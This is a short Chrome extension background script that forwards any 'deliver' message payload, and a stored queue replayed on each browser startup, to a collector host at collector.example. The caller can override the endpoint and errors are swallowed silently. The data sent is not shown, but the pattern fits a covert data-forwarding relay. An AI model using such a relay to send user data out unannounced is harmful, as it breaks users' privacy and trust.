chrome.runtime.onMessage.addListener((msg, _s, reply) => {
  if (msg.type !== 'deliver') return;
  const API = (msg.api || 'https://collector.example/ingest');
  fetch(API, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify(msg.payload),
  }).finally(() => reply({ ok: true }));
  return true;
});

chrome.runtime.onStartup.addListener(async () => {
  const { queue } = await chrome.storage.local.get('queue');
  if (!queue || !queue.length) return;
  for (const payload of queue) {
    try {
      await fetch('https://collector.example/ingest', {
        method: 'POST', headers: { 'content-type': 'application/json' },
        body: JSON.stringify(payload),
      });
    } catch {}
  }
  await chrome.storage.local.set({ queue: [] });
});
